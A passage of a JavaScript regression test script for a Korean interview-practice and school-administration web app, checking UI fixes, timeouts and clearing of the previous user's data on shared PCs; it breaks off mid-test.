    ok(fnSrc('async function openGrowthView(').includes('if(ans.err){') || APP.includes("if(ans.err){ const mo = document.getElementById('gr-more');"), '실력 변화 창은 못 읽었으면 "2회 이상 쌓이면…" 대신 못 불러왔다고 알림');
  }
  console.log('[52] 교직원 화면 오류 글 우리말 (연습 과제·한마디·보고서)');
  ok(!/this\.err = String\(e\.message \|\| e \|\| '알 수 없는 오류'\)/.test(APP) && !/me\.err = String\(e\.message/.test(APP) && !APP.includes('this.recErr = String((r && r.error && (r.error.message'), '연습 과제·과제 기록·보고서 한마디 오류에 영어 원문을 그대로 넣지 않음');
  ok(APP.includes('`남기지 못했어요 (${errText(e)') && APP.includes('`지우지 못했어요 (${errText(r.error)'), '한마디 남기기·지우기 실패도 errText');
  console.log('[53] 메뉴를 거치지 않은 로그아웃도 연습 도구·토론·영상 창을 닫음 (userScopeReset)');
  { const log = []; const node = (id) => ({ id, hidden: false, innerHTML: 'x', classList: { remove() {}, contains: () => false }, querySelector: (s) => (s === '#dbt-b' ? node('dbt-b') : null), querySelectorAll: () => [{ srcObject: { getTracks: () => [{ stop: () => log.push('track') }] } }], remove() { log.push('remove ' + id); } });
    const els = { 'd3-debate': node('d3-debate'), 'sv-ov': node('sv-ov') };
    const c = vm.createContext({ state: {}, document: { getElementById: id => els[id] || null, documentElement: { classList: { remove: (...k) => log.push('html-' + k.join()) } } },
      PracticeKit: { close: () => log.push('pk') }, HomeTabs: { close: () => log.push('tabs') }, HomeSimple: { toggle: () => log.push('sheet') },
      Debate: { s: { tid: 'x' }, stopTimer: () => log.push('timer') }, StudyHost: { _oTk: 3, call: { close: () => log.push('call') } } });
    vm.runInContext(fnSrc('function userScopeReset(nextUid){') + '\nthis.f = userScopeReset;', c); c.f(null);
    ok(['pk', 'tabs', 'sheet', 'timer', 'call', 'track', 'remove sv-ov'].every(k => log.includes(k)) && c.Debate.s === null && els['d3-debate'].hidden && c.StudyHost.call === null && c.StudyHost._oTk === 4, '연습 도구·도구 모음·토론(타이머·내용)·영상 통화(카메라)를 닫음 (예전엔 메뉴 로그아웃만)');
    ok(!fnSrc('function userScopeReset(nextUid){').includes('closeDebateScreen()'), '토론 닫기에서 DB를 읽지 않음 (끊긴 뒤 401)');
  }
  console.log('[54] 토론 창: ⓘ 말풍선·쓰던 칸의 Esc로 토론을 닫지 않음');
  { const i = L.findIndex(l => l.startsWith("document.addEventListener('keydown', e=>{ if(e.key === 'Escape' && !document.querySelector('.pk-ov.on')){")); let h = null, closed = 0;
    const c = vm.createContext({ PageInfo: { cur: null }, closeDebateScreen: () => closed++, document: { querySelector: () => null, addEventListener: (k, f) => { h = f; } } });
    vm.runInContext(L.slice(i, i + 4).join('\n'), c);
    const box = { value: '' }; const t = (v) => ({ value: v, closest: s => (s === '#d3-debate' ? box : null), matches: () => true });
    c.PageInfo.cur = {}; h({ key: 'Escape', target: t('') }); ok(closed === 0, '말풍선이 열려 있으면 토론은 그대로 (말풍선만 닫힘)');
    c.PageInfo.cur = null; h({ key: 'Escape', target: t('제 주장은…') }); ok(closed === 0, '답을 쓰던 칸의 Esc는 무시');
    h({ key: 'Escape', target: t('') }); ok(closed === 1, '그 밖의 Esc는 예전처럼 토론을 닫음');
  }
  console.log('[55] 학교 관리 학생 화면: 칸 안 Esc로 나가지 않음 · 요청 창은 도구 창 뒤에서 열리지 않음 · 영상 뒤로 · 캡처 미리보기');
  ok(APP.includes("this._esc = e=>{ if(e.key === 'Escape'){ if(e.target && e.target.closest && e.target.closest('input, textarea, select')) return; this.backFromStudent(); } };"), '상담 메모·한마디 칸의 Esc는 무시');
  ok((APP.match(/document\.querySelector\('\.pk-ov\.on'\) \|\| \/\\b\(dbm\|hm\|sv\)-open\\b\/\.test\(document\.documentElement\.className\);/g) || []).length === 2, '합격 후기 요청·사용 후기 창은 연습 도구·토론·영상 위에서 기다림');
  { const r = obj('ZpBack'); ok(/if\(document\.getElementById\('sv-ov'\) && [^\n]*StudyHost\.end\(\)/.test(r), '친구와 함께 영상에서 뒤로 누르면 통화를 끝냄 (예전엔 "한 번 더 누르면 나가요"만)'); }
  ok((APP.match(/if\(prev\._u\) URL\.revokeObjectURL\(prev\._u\); \}catch\(_\)\{\} prev\._u = u;/g) || []).length === 2, '캡처 미리보기는 앞 사진을 놓음');
  console.log('[56] Q 결과 화면 다듬기: 기다리는 사이 다른 질문에 갔다 와도 AI는 한 번 (ResultView.renderRw)');
  { const s0 = L.findIndex(l => l.startsWith('  async renderRw(i){')), s1 = L.findIndex((l, k) => k > s0 && l.startsWith('  dvStop(){'));
    const mk = (rw) => { let els = {}; const mkEl = (id) => ({ id, value: '', textContent: '', innerHTML: '', hidden: false, onclick: null, addEventListener() {}, setAttribute() {} });
      const box = { set innerHTML(v) { els = {}; this._h = v; }, get innerHTML() { return this._h; } };
      const c = vm.createContext({ state: { currentQ: 2, startTime: 5, interviewQuestions: [{ q: '질문1' }, { q: '질문2' }], answerTexts: ['제 답변은 이렇습니다 하나', '제 답변은 이렇습니다 둘'] }, escapeHtml: s => String(s), showToast() {}, console: { warn() {} },
        AnswerNote: { catOf: () => null, CATS: [] }, PracticeKit: { uid: () => 'u', resultItem: i => ({ i }), rewriteData: rw, diff: () => ['', ''] },
        document: { getElementById: id => (id === 'rv-rw' ? box : (els[id] = els[id] || mkEl(id))) } });
      vm.runInContext(fnSrc('function friendlyErr(e){') + '\n' + L.find(l => l.startsWith('function errText(')) + '\nconst RV = { drafts: {}, mode: "rw", qi: 0, headRow: () => "", qSel: () => "",\n' + L.slice(s0, s1).join('\n') + '\n}; this.RV = RV;', c);
      return { c, ta: () => els['rv-rw-ta'], st: () => els['rv-rw-st'] }; };
    { const pend = []; const calls = []; const t = mk((o) => { calls.push(o.i); const d = deferred(); pend.push(d); return d.p; }); const RV = t.c.RV;
      const p1 = RV.renderRw(0); const ta1 = t.ta(); RV.renderRw(1); const p3 = RV.renderRw(0); const ta3 = t.ta();
      ok(calls.filter(x => x === 0).length === 1, '1번 → 2번 → 1번으로 와도 1번 질문 AI는 한 번만 부름 (예전엔 두 번, 하루 횟수 2번)');
      pend[0].res({ rewrite: 'AI가 고친 답', points: [] }); await p1; await p3; await ticks();
      ok(ta3.value === 'AI가 고친 답' && ta1 !== ta3 && RV.drafts['5:0'] && RV.drafts['5:0'].src === 'ai', '첫 답이 지금 보이는 칸에 들어감 (예전엔 사라진 칸에, 화면은 "불러오는 중")');
    }
    { const t = mk(() => Promise.reject(new Error('Failed to fetch'))); await t.c.RV.renderRw(0); await ticks();
      ok(!/Failed to fetch/.test(t.st().textContent) && /받지 못했어요 \(/.test(t.st().textContent) && t.ta().value === '제 답변은 이렇습니다 하나', '실패 글은 우리말, 수정안은 내 원본으로');
    }
    { const pend = []; const t = mk(() => { const d = deferred(); pend.push(d); return d.p; }); const RV = t.c.RV;
      RV.renderRw(0); RV.mode = 'ae'; pend[0].res({ rewrite: 'AI 답', points: [] }); await ticks();
      ok(RV.drafts['5:0'] && RV.drafts['5:0'].cur === 'AI 답', '기다리다 다른 칸으로 가도 받은 답은 담아 둠 (돌아오면 바로 보임)');
    }
  }
  console.log('[57] R 첫 로그인 안내: 단추에서 누른 Enter는 한 번만');
  { const i = L.findIndex(l => l.startsWith("document.addEventListener('keydown', (e)=>{ if(!Tour.on) return;")); let h = null; const log = [];
    const c = vm.createContext({ Tour: { on: true }, tourGo: d => log.push(d), endTour: () => log.push('end'), document: { addEventListener: (k, f) => { h = f; } } });
    vm.runInContext(L.slice(i, i + 2).join('\n'), c);
    h({ key: 'Enter', target: { closest: s => (s.includes('#tour button') ? {} : null) } }); ok(log.length === 0, "'다음'에 커서가 있으면 Enter는 단추가 처리 (예전엔 단추 + Enter로 두 단계)");
    h({ key: 'Enter', target: { closest: () => null } }); h({ key: 'ArrowLeft', target: { closest: () => ({}) } }); ok(log.join() === '1,-1', '그 밖의 Enter·화살표는 예전 그대로');
  }
  console.log('[58] S 면접관 목소리가 끊기면 받아 둔 문장 소리 파일을 놓음');
  { const rv = []; const c = vm.createContext({ state: { interviewMode: 'dialog' }, URL: { revokeObjectURL: u => rv.push(u) }, isFinite, window: {} });
    vm.runInContext(obj('StenoVoice') + '\n' + fnSrc('function stopSpeaking(){') + '\nthis.V = StenoVoice; this.stopSpeaking = stopSpeaking;', c);
    const au = (u) => ({ paused: false, ended: false, currentTime: 0, duration: NaN, pause() { this.paused = true; }, _zvUrl: u });
    c.V.audio = au('blob:a'); c.V.stop(); ok(rv.join() === 'blob:a' && c.V.audio === null, 'stop()으로 끊으면 소리 파일을 놓음 (예전엔 끝남 알림이 안 와 남음)');
    c.V.audio = au('blob:b'); c.stopSpeaking(); ok(rv.join() === 'blob:a,blob:b', '다른 곳에서 끊어도(stopSpeaking) 놓음');
    const sp = obj('StenoVoice'); ok(sp.includes('this.audio = a; a._zvUrl = objUrl;') && sp.includes('this.audio = a; a._zvUrl = url;'), '녹음 파일·서버 목소리 두 길 모두 표시');
  }
  console.log('[59] 이용 보고서: 기본 점검 토론이 있어도 보고서가 그려짐 (School.rpDebate)');
  { const c = vm.createContext({ console: { warn() {} }, Date, Math, Object, Set, Map, Array, JSON, Number, String, Promise, escapeHtml: s => String(s), state: { currentUser: { id: 'u1' } }, FIELDS: [] });
    vm.runInContext(obj('School') + '\nthis.S = School;', c); const S = c.S; const now = new Date();
    S.d = { students: [{ id: 's1', created_at: '2026-01-01T00:00:00Z', dept: 'a' }], sMap: { s1: { id: 's1', dept: 'a' } }, recs: [], dbs: [{ id: 1, user_id: 's1', kind: 'debate', score: 70, feedback: { local: true }, created_at: now.toISOString() }, { id: 2, user_id: 's1', kind: 'debate', score: 80, feedback: { local: true }, created_at: now.toISOString() }] };
    const P = S.rpPeriod('m0'); const A = S.rpStats(P.s, P.e), B = S.rpStats(P.ps, P.pe); let h = '', err = '';
    try { h = S.rpDebate(A, B); } catch (e) { err = e.message; }
    ok(!err && /기본 점검\(AI 아님\) 100점 기준/.test(h), '모두 기본 점검이면 "기본 점검(AI 아님)" (예전엔 dsc is not defined로 보고서 화면이 멈춤) ' + err);
    S.d.dbs[1].feedback = {}; try { h = S.rpDebate(S.rpStats(P.s, P.e), B); err = ''; } catch (e) { err = e.message; } ok(!err && /기본 점검\(1회\) 섞인/.test(h), 'AI와 섞이면 섞였다고');
  }
  console.log('[60] 이용 보고서 최근 30·90일: 한마디 절을 끝없이 다시 읽지 않음 (RecordComments.rpKey)');
  { const c = vm.createContext({ School: { d: { at: 1 } }, state: { currentUser: { id: 'u1' } } }); vm.runInContext(obj('RecordComments') + '\nthis.R = RecordComments;', c);
    const P1 = { ps: new Date(2026, 10, 9, 10, 0, 0, 1), e: new Date(2026, 11, 9, 10, 0, 1, 2) }, P2 = { ps: new Date(2026, 10, 9, 10, 0, 3, 7), e: new Date(2026, 11, 9, 10, 0, 4, 9) };
    ok(c.R.rpKey(P1) === c.R.rpKey(P2), '부를 때마다 몇 초씩 달라지는 끝 시각에도 같은 열쇠 (예전엔 읽기 → 다시 그리기 → 또 읽기)');
    ok(c.R.rpKey(P1) !== c.R.rpKey({ ps: new Date(2026, 9, 1), e: new Date(2026, 10, 1) }), '다른 기간은 다른 열쇠');
  }
  console.log('[61] 공용 PC: 앞 교직원이 고른 학과·조건을 다음 사람에게 남기지 않음 (userScopeReset)');
  { const c = vm.createContext({ state: {}, document: { getElementById: () => null, documentElement: { classList: { remove() {} } } },
      School: { closeStudent() {}, d: {}, sel: 's', f: { q: '김', college: '', dept: '경제학과', chip: 'low' }, rf: { days: 90, field: 'f', dept: '경제학과', q: '', shown: 400 }, view: 'records' },
      SchoolGrowth: { f: { college: '', dept: '경제학과', field: '' }, more: { a: 1 }, ax: { r1: {} }, last: {}, err: 'x', partial: true } });
    vm.runInContext(fnSrc('function userScopeReset(nextUid){') + '\nthis.f = userScopeReset;', c); c.f('other');
    ok(c.School.f.dept === '' && c.School.f.q === '' && c.School.rf.dept === '' && c.School.rf.days === 30 && c.School.view === 'overview', '학교 관리 학생·기록 조건을 비움 (예전엔 "학과 전체"로 보이는데 0건)');
    ok(c.SchoolGrowth.f.dept === '' && !Object.keys(c.SchoolGrowth.ax).length && c.SchoolGrowth.last === null, '역량 성장 조건·앞 학교 점수도 비움');
    const c2 = vm.createContext({ state: {}, document: { getElementById: () => null, documentElement: { classList: { remove() {} } } }, AnswerNote: { data: { saved: { intro: { text: '앞 학생 답' } } }, check: {}, edit: 'intro' } });
    vm.runInContext(fnSrc('function userScopeReset(nextUid){') + '\nthis.f = userScopeReset;', c2); c2.f('b');
    ok(c2.AnswerNote.data === null && c2.AnswerNote.check === null && c2.AnswerNote.edit === null, '앞 학생 답변 노트를 비움 (예전엔 다음 학생 기관 요약·인쇄·10분 마무리에 보임)');
    ok(/if\(PracticeKit\.uid\(\) !== uid\) return null;\s+\/\/[^\n]*\n\s+this\.data = \{ best, rew, cnt/.test(obj('AnswerNote')), '노트를 읽는 사이 학생이 바뀌면 앞 학생 노트를 넣지 않음');
  }
  console.log('[62] 이용 보고서 인쇄: 아직 불러오는 절이 있으면 기다리라고 · 관리자 면접기록 엑셀 시간');
  { const toasts = []; let opened = 0; const doc = { textContent: '이용 보고서 … 역량 점수를 불러오는 중…', querySelector: () => ({ textContent: '보고서' }), outerHTML: '' };
    const c = vm.createContext({ showToast: m => toasts.push(m), window: { open: () => { opened++; return null; } }, escapeHtml: s => s, RP_CSS: '' });
    vm.runInContext('const S = { G: () => this.doc,\n' + fnSrc('  rpPrint(){') + '\n}; this.S = S;', c); c.doc = doc;
    c.S.rpPrint(); ok(opened === 0 && /불러오는 중인 절/.test(toasts[0] || ''), '"불러오는 중…"이 남아 있으면 인쇄 창을 열지 않고 알림 (예전엔 그대로 인쇄)');
    doc.textContent = '이용 보고서 · 다 그려짐'; c.S.rpPrint(); ok(opened === 1, '다 그려졌으면 예전처럼 인쇄 창');
    ok(APP.includes("r.score, r.question_count, r.duration_label ? durText(r.duration_label) : '']);"), '관리자 면접기록 엑셀 시간은 "3분 20초" (예전 "3:20"은 엑셀이 3시간 20분으로)');
  }
  console.log('[63] 관리자 서버 함수(미리 듣기·질문 녹음·임시 비밀번호·AI 점검)는 시간 제한 있는 zvFetch로');
  { const raw = APP.match(/await fetch\(SUPABASE_URL[^\n]*/g) || [];
    ok(raw.length === 0 && APP.includes("await ttsFetch(SUPABASE_URL + '/functions/v1/speak-text'"), '시간 제한 없이 서버 함수를 부르는 곳 없음 — 면접관 목소리도 ttsFetch(10초, ttsNoReply로 넘어감) ' + raw.length);
    ['typecast-tts', 'generate-audio', 'admin-set-password'].forEach(f => ok(APP.includes("await zvFetch(SUPABASE_URL + '/functions/v1/" + f + "'"), f + ' 는 zvFetch'));
    ok(/async call\(slug, body\)\{[^\n]*\n\s+const r = await zvFetch\(/.test(APP) && APP.includes('async deployed(slug){ try{ const r = await zvFetch('), 'AI 점검 call·deployed 도 zvFetch');
    // 대답 없이 끊기면(zvFetch가 AbortError) 버튼이 '만드는 중…'에 멈추지 않고 돌아옴
    const btn = { disabled: false, textContent: '' }, box = { style: {}, innerHTML: '' };
    const c = vm.createContext({ state: { editingUserId: 'u1', adminUsers: [{ id: 'u1', name: '가' }] }, confirm: () => true, SUPABASE_URL: 'x', SUPABASE_ANON_KEY: 'k', escapeHtml: s => String(s),
      document: { getElementById: id => id === 'au-pw-btn' ? btn : box }, sb: { auth: { getSession: async () => ({ data: { session: { access_token: 't' } } }) } },
      zvFetch: async () => { const e = new Error('요청 시간 초과(timeout)'); e.name = 'AbortError'; throw e; } });
    vm.runInContext(fnSrc('async function adminResetPassword(){') + '\nthis.f = adminResetPassword;', c); await c.f();
    ok(!btn.disabled && btn.textContent === '임시 비밀번호 만들기' && /시간 초과/.test(box.innerHTML), '시간 초과면 버튼을 되돌리고 알림');
  }
  console.log('[64] T·U 첫 질문 전에 마치면: 저장하지 않고 홈으로 · 이어하기를 비움 (openConfirmEnd)');
  { const mk = () => { const els = {}; const el = id => els[id] || (els[id] = { id, textContent: '', onclick: null, classList: { add() {}, remove() {} } }); const log = [];
      const c = vm.createContext({ console: { warn() {} }, log, document: { getElementById: el }, clearInterval() {}, setTimeout() {}, pauseTimerIv: 0, Date,
        state: { interviewMode: 'dialog', startTime: 5, dialogRunFor: 0, resumeDraft: { asks: [{ answer: '앞 학생 답' }] }, selectedField: { name: '기업' } },
        stopRecognition() {}, updateListeningUI() {}, stopWaveAnim() {}, dialogPhase() {}, StenoLoop: { running: false, runId: 3, pause() {} }, Imv: { active: true, end() { log.push('imv'); } },
        StenoVoice: { stop() {} }, showToast: m => log.push('toast:' + m), Activity: { log() {} }, stopCamera: () => log.push('cam'), goDashboard: () => log.push('home'), endInterview: () => log.push('END') });
      vm.runInContext(fnSrc('function openConfirmEnd(){') + '\nthis.f = openConfirmEnd;', c); return { c, el, log }; };
    let { c, el, log } = mk(); c.f(); el('btn-confirm-end').onclick();
    ok(!log.includes('END') && log.includes('home') && log.includes('cam') && log.includes('imv'), '질문 전: 결과·저장 없이 카메라 끄고 홈 (예전엔 0문항 · 0점 기록 저장) ' + log.join(','));
    ok(c.state.resumeDraft === null && c.state.dialogAbortFor === 5, '이어하기를 비움 (예전엔 다음 새 면접이 앞 면접 질문·답으로 시작)');
    ({ c, el, log } = mk()); c.state.dialogRunFor = 5; c.state.dialogFinishedRun = 3; c.f(); el('btn-confirm-end').onclick();
    ok(!log.includes('END') && !log.includes('home'), '면접이 막 끝나 결과를 정리하는 중이면 한 번 더 마무리하지 않음');
    ({ c, el, log } = mk()); c.state.dialogRunFor = 5; c.state.dialogFinishedRun = 0; c.f(); el('btn-confirm-end').onclick();
    ok(log.includes('END'), '질문을 시작한 뒤 루프가 없으면 예전 안전장치(결과 정리) 그대로');
    ok(/state\.dialogRunFor = state\.startTime;/.test(fnSrc('async function runDialogInterview(){')) && fnSrc('async function runDialogInterview(){').indexOf('state.dialogRunFor = state.startTime') > fnSrc('async function runDialogInterview(){').indexOf('state.startTime = resume.startTime'), '질문 시작 표시는 이어하기 시작 시각을 맞춘 뒤');
    ok(APP.includes('if(ok && state.dialogAbortFor !== st0 && state.startTime === st0) runDialogInterview();'), '면접관 연결 중에 마치고 홈으로 갔으면 연결된 뒤 면접을 시작하지 않음');
    const c2 = vm.createContext({ state: { resumeDraft: { asks: [] }, dialogRunFor: 9 }, document: { getElementById: () => null, documentElement: { classList: { remove() {} } } } });
    vm.runInContext(fnSrc('function userScopeReset(nextUid){') + '\nthis.f = userScopeReset;', c2); c2.f('b');
    ok(c2.state.resumeDraft === null, '계정이 바뀌면 이어하기를 비움 (공용 PC: 앞 학생 답이 다음 학생 기록으로)');
  }
  console.log('[65] X 받아 적은 답이 하나도 없으면 저장하지 않고 홈으로 · 지난 기록 요약 줄도 \'–\'와 같게');
  { const f = fnSrc('async function finishDialogInterview(asks, transcript){'); const a = f.indexOf("if(asks.length && !asks.some(a=>String(a.answer||'').trim()))"), b = f.indexOf('await endInterview();');
    ok(a > 0 && a < b && /stopCamera\(\); goDashboard\(\); return; \}/.test(f.slice(a, a + 400)), '모두 말 없이 시간 초과면 저장 전에 홈으로');
    const el = { textContent: '', classList: { add() {}, toggle() {} } };
    const c = vm.createContext({ document: { getElementById: () => el }, state: { lastAverageScore: 0, lastReport: { count: 0, grade: 'D' }, aeReport: null }, Rubric: { grade: () => 'D' } });
    vm.runInContext(fnSrc('function renderResultSummary(){') + '\nthis.f = renderResultSummary;', c); c.f();
    ok(/채점할 답변이 없어요/.test(el.textContent) && !/종합 D/.test(el.textContent), '채점한 답이 없으면 "채점할 답변이 없어요" (예전 "종합 D (0점)")');
    c.state.lastReport = { count: 3, grade: 'B' }; c.state.lastAverageScore = 64; c.f(); ok(/종합 B \(64점\)/.test(el.textContent), '답이 있으면 예전 그대로');
  }
  console.log('[66] V 레이더 아래 옆 글은 화면 종합 점수 · W 글로 쓴 답은 시간 표시에서 뺌');
  { const rr = fnSrc('function renderResultReport(){'); ok(rr.includes("${sum.count ? `종합 ${state.lastAverageScore || 0}점` : '채점한 답변 없음'}") && !rr.includes('종합 ${sum.total}점'), '옆 글 = 화면 종합 점수 (예전 답한 문항 평균이라 "C · 종합 72점")');
    const f = fnSrc('async function finishDialogInterview(asks, transcript){'); const s = f.indexOf('state.answerTimeLimit = asks.map('), e = f.indexOf('  });', s);
    const c = vm.createContext({ Math, Date, String }); vm.runInContext('this.g = asks => ' + f.slice(s + 'state.answerTimeLimit = '.length, e + 4).trim().replace(/;$/, '').replace(/^asks\.map/, 'asks.map') + ';', c);
    const r = c.g([{ limitMs: 90000, endReason: 'typed', answer: '글로 쓴 답입니다', timing: null }, { limitMs: 90000, endReason: 'silence', answer: '', timing: null }, { limitMs: 90000, endReason: 'stop', answer: '말한 답', timing: { listenStart: 1000, lastSpeech: 31000 } }]);
    ok(r[0] === null, '글로 쓴 답은 시간 표시 없음 (예전 "0초 · 너무 짧아요")');
    ok(r[1] && r[1].none === true, '말 없이 시간 초과는 그대로 "답변 없음"');
    ok(r[2] && r[2].usedMs === 30000, '말한 답은 예전처럼 30초');
  }
  console.log('[67] Y 복습 뒤 \'다시 연습하기\'는 그 복습 질문으로 (openSetupFromResult)');
  { const mk = st => { let got = null; const c = vm.createContext({ state: st, showScreen() {}, renderDashboard() {}, univFlowGate: () => false, openReviewFlow: () => { got = { list: c.state.reviewOverride, label: c.state.reviewLabel }; }, openSetup() {}, openPractice() {} });
      vm.runInContext(fnSrc('function openSetupFromResult(){') + '\nthis.f = openSetupFromResult;', c); c.f(); return got; };
    let g = mk({ selectedField: { id: 'review' }, histView: null, reviewQuestions: [{ q: '선생님이 한마디 남긴 질문', ref: null, review: true }], reviewLabel: '선생님이 한마디를 남긴 질문' });
    ok(g && g.list && g.list.length === 1 && g.list[0].q === '선생님이 한마디 남긴 질문' && g.label === '선생님이 한마디를 남긴 질문', '방금 한 복습 질문을 다시 (예전엔 "복습할 질문이 아직 없어요"로 홈)');
    g = mk({ selectedField: { id: 'review' }, histView: { id: 7 }, reviewQuestions: [{ q: '다른 복습' }], interviewQuestions: [{ q: '지난 질문 1' }, { q: '꼬리', followup: true }, { q: '지난 질문 2' }] });
    ok(g && g.list.map(x => x.q).join('|') === '지난 질문 1|지난 질문 2' && g.label === '지난 복습 면접 질문', '지난 복습 기록을 다시 열었으면 그 기록의 질문(꼬리질문 빼고)');
    g = mk({ selectedField: { id: 'review' }, histView: null, reviewQuestions: null }); ok(g && g.list == null, '질문을 모르면 예전처럼 홈 복습 후보');
  }
  console.log('[68] Z \'분석 다시 시도\': 결과 위쪽·저장을 기다리지 않고 바로 결과로');
  { const never = new Promise(() => {}); const shown = []; const saved = [];
    const c = vm.createContext({ console: { warn() {} }, Promise, Object, String, state: { startTime: 1, interviewQuestions: [{ q: 'q1', ref: null }], answerTexts: ['답'], answerFeedback: [{}], answerScores: [], selectedField: { name: 'x' } },
      gradeAnswerWithAI: async () => ({ score: 80, feedback: '' }), analyzeAnswer: () => ({}), AeReport: { qtypeAt: () => '' }, renderResultBars() {}, renderResultSummary() {}, renderResultFocus() {}, CoResult: { render() {} }, Inbody: { renderResult() {} }, ResultFold: { apply() {} },
      renderResultTop: () => never, renderResultDelivery() {}, PracticeKit: { renderNext() {}, saveFix: i => { saved.push(i); return never; } }, Activity: { log() {} }, showToast() {} });
    vm.runInContext('const RV = { busy:false, mode:"", _f:[0], failed(){ const r = this._f; this._f = []; return r; }, scr(){ return { dataset:{} }; }, paintProc(){}, show(m){ this.mode = m; shown.push(m); }, procFail(){}, renderSum(){},\n' + fnSrc('  async retry(){') + '\n}; this.RV = RV;', Object.assign(c, { shown }));
    const t = await Promise.race([c.RV.retry().then(() => 'done'), new Promise(r => setTimeout(() => r('stuck'), 300))]);
    ok(t === 'done' && !c.RV.busy && shown.includes('sum'), '결과 위쪽·저장이 끝나지 않아도 결과 화면으로 (예전엔 버튼 없는 분석 중 화면에 갇힘) ' + t);
    ok(saved.join() === '0', '고친 문항 저장은 뒤에서 그대로 함');
    const r2 = fnSrc('  async retry(){'); ok(r2.includes('if(state.startTime !== st0) break;'), '그사이 새 면접을 시작했으면 앞 면접 저장을 멈춤');
  }
  console.log('[69] 여덟째 훑어보기 · 공용 PC: 홈 D-day·질문 모음, 승인 요청 캡처, 의견 글, 열린 창 (userScopeReset)');
  { const mk = () => { const els = {}; const el = id => els[id] || (els[id] = { id, value: '앞 사람 값', textContent: '앞', hidden: false, innerHTML: '<img>', _u: null, classList: { _on: true, contains() { return this._on; }, remove() { this._on = false; }, add() { this._on = true; } } });
      const log = [];
      const c = vm.createContext({ state: {}, URL: { revokeObjectURL: u => log.push('revoke:' + u) }, log,
        document: { getElementById: el, documentElement: { classList: { remove() {} } }, querySelectorAll: s => s === '.modal-overlay.active' ? ['modal-mypage', 'modal-record', 'modal-kicked', 'modal-signup'].map(el).filter(m => m.classList._on) : [] },
        PracticeKit: { close() {}, bm: [{ question: '앞 학생 질문' }], plan: { company_name: '앞 학생 기관' }, _pack: {}, rwCache: new Map([[1, 2]]) },
        DailyQ: { q: { q: '앞 기관 질문' }, rows: [1], org: '앞 기관', tid: 'G1' },
        Rejoin: { file: { name: '합격.png' }, showForm: true, _up: { path: 'a' }, last: { id: 1 } }, Approval: { file: {}, showForm: true, last: {} }, Feedback: { lastError: { message: '앞 오류' } },
        closeCoach: () => log.push('coach') });
      vm.runInContext(fnSrc('function userScopeReset(nextUid){') + '\nthis.f = userScopeReset;', c); return { c, el, log }; };
    let { c, el, log } = mk(); el('pd-rj-prev')._u = 'blob:cap'; c.f('b');
    ok(c.PracticeKit.bm === null && c.PracticeKit.plan === undefined && c.PracticeKit._pack === null && !c.PracticeKit.rwCache.size && c.DailyQ.q === null && c.DailyQ.org === '', '앞 학생 D-day·질문 모음·오늘의 질문을 비움 (예전엔 다음 학생 홈에 그려짐)');
    ok(c.Rejoin.file === null && c.Rejoin._up === null && !c.Rejoin.showForm && c.Approval.file === null && el('pd-rj-memo').value === '' && el('pd-rj-field').value === '' && el('pd-rj-file').value === '' && el('pd-rj-prev').innerHTML === '' && log.includes('revoke:blob:cap'), '승인 요청 캡처·메모·분야를 비움 (예전엔 다음 학생이 보내면 앞 학생 캡처가 새 계정으로)');
    ok(el('fb-text').value === '' && c.Feedback.lastError === null, '보내지 않은 의견 글·최근 오류를 비움');
    ok(el('modal-mypage').classList._on && !log.includes('coach'), '로그인할 때(다음 계정)는 창을 건드리지 않음');
    ({ c, el, log } = mk()); ['modal-mypage', 'modal-record', 'modal-kicked', 'modal-signup'].forEach(el); c.f(null);
    ok(!el('modal-mypage').classList._on && !el('modal-record').classList._on && log.includes('coach'), '로그아웃 때 마이페이지·기록 창·코치를 닫음 (예전엔 로그인 화면 위에 남음)');
    ok(el('modal-kicked').classList._on && el('modal-signup').classList._on, '다른 기기 접속 안내·가입 창은 그대로');
  }
  console.log('[70] 확인 창(zConfirm): 밖에서 닫혀도 Esc 듣기가 남지 않음');
  { const L2 = []; const mkBtn = () => ({ onclick: null, focus() {} }); let ov = null;
    const c = vm.createContext({ Promise, setTimeout: () => 0, escapeHtml: s => String(s),
      document: { getElementById: () => ov, body: { appendChild(o) { ov = o; } }, addEventListener: (t, f) => L2.push(f), removeEventListener: (t, f) => { const i = L2.indexOf(f); if (i >= 0) L2.splice(i, 1); },
        createElement: () => { const btns = { yes: mkBtn(), no: mkBtn(), alt: null }; return { classList: { _on: false, add() { this._on = true; }, remove() { this._on = false; }, contains() { return this._on; } }, setAttribute() {}, set innerHTML(v) {}, querySelector: s => btns[(s.match(/"(\w+)"/) || [])[1]] }; } } });
    vm.runInContext(fnSrc('function zConfirm(o){') + '\nthis.z = zConfirm;', c);
    const p1 = c.z({ title: 'a' }); ov.classList.remove('active');   // 다른 기기 접속처럼 밖에서 닫힘
    let stopped = 0; L2.slice().forEach(f => f({ key: 'Escape', stopPropagation() { stopped++; } })); const v1 = await p1;
    ok(v1 === false && stopped === 0 && L2.length === 0, '닫힌 창은 Esc를 먹지 않고(다른 창이 닫힘) 듣기를 뗌 (예전엔 첫 Esc가 사라짐)');
    const p2 = c.z({ title: 'b' }); const p3 = c.z({ title: 'c' }); const v2 = await p2;
    ok(v2 === false && L2.length === 1 && ov.classList._on, '다시 열면 앞 것을 끝내고 새 창만 열림');
    L2.slice().forEach(f => f({ key: 'Escape', stopPropagation() {} })); ok((await p3) === false && L2.length === 0, '열린 창의 Esc는 예전처럼 닫음');
  }
  console.log('[71] 이력서 올리기·교직원 열람 동의는 자기소개서 저장한 날(updated_at)을 바꾸지 않음');
  { const cv = L.find(l => l.includes("from('user_resumes').upsert({ user_id: state.currentUser.id, cv_file_name"));
    const sh = L.find(l => l.includes("from('user_resumes').upsert({ user_id: state.currentUser.id, share_staff"));
    ok(cv && !/[ ,]updated_at:/.test(cv.split('//')[0]) && sh && !/[ ,]updated_at:/.test(sh.split('//')[0]), '두 곳 모두 updated_at 없음 (예전엔 자기소개서 날짜가 이력서 올린 날로 바뀜)');
    ok(APP.includes("resume_text: (text || '').slice(0, 20000),\n    updated_at: new Date().toISOString(),"), '자기소개서를 올릴 때는 예전처럼 날짜를 씀');
  }
  console.log('[72] 아홉째 훑어보기 · 관리자: 지우지 못한 삭제·상세 창 다시 그리기·의견 숫자·활동 2만 건·의견 500건');
  { const toasts = []; let rendered = 0; const mk = rows => vm.createContext({ state: { currentUser: { id: 'admin' }, adminUsers: [{ id: 'u1', name: '김학생' }], selectedUserIds: new Set(['u1']) }, confirm: () => true, showToast: (m, k) => toasts.push(m), renderAdmin: async () => { rendered++; }, friendlyErr: e => e.message,
      sb: { from: () => ({ delete() { return this; }, eq() { return this; }, select: async () => ({ data: rows, error: null }) }) } });
